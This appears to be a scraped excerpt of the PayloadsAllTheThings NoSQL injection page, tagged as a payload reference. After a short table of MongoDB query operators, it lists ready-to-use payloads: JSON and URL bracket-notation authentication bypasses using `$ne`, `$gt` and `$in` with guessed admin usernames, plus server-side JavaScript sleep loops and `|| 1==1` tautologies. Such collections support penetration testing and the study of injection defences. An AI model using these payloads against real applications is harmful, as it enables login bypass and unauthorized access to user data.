---
title: "NoSQL Injection - Payloads All The Things"
author: swisskyrepo
url: https://swisskyrepo.github.io/PayloadsAllTheThings/NoSQL%20Injection/
date_scraped: 2026-11-28 (from search index excerpt)
platform: other
disclosed_report: none
bounty: not stated
vuln_class: nosqli
---

<!-- Captured from the Firecrawl search index excerpt (the PayloadsAllTheThings NoSQL page). Candidate #07. Payload reference. -->

# PayloadsAllTheThings - NoSQL Injection

## Methodology
Unlike SQLi, NoSQLi often exploits JSON-based queries and operators like `$ne`, `$gt`, `$regex`, `$where` in MongoDB.

## Operator reference
| Operator | Description |
|----------|-------------|
| `$ne` | not equal |
| `$gt` | greater than |
| `$lt` | lower than |
| `$nin` | not in |
| `$in` | in array |
| `$regex` | regex match |
| `$where` | JS expression |
| `$exists` | field exists |

## Authentication bypass (JSON body)
```
{"username": {"$ne": null}, "password": {"$ne": null}}
{"username": {"$ne": "foo"}, "password": {"$ne": "bar"}}
{"username": {"$gt": undefined}, "password": {"$gt": undefined}}
{"username": {"$gt":""}, "password": {"$gt":""}}
{"username":{"$in":["Admin","4dm1n","admin","root","administrator"]},"password":{"$gt":""}}
```

## URL / bracket-notation form (PHP/Express arrays)
```
username[$ne]=1&password[$ne]=1
username[$regex]=^adm&password[$ne]=1
[$ne]=1
{$gt: ''}
```

## Server-side JS / time delay
```
';sleep(5000);
';it=new Date();do{pt=new Date();}while(pt-it<5000);
|| 1==1
|| 1==1//
|| 1==1%00
```

(See source 06 for the extended HackTricks arsenal and cr0hn/nosqlinjection_wordlists for the full fuzz list.)
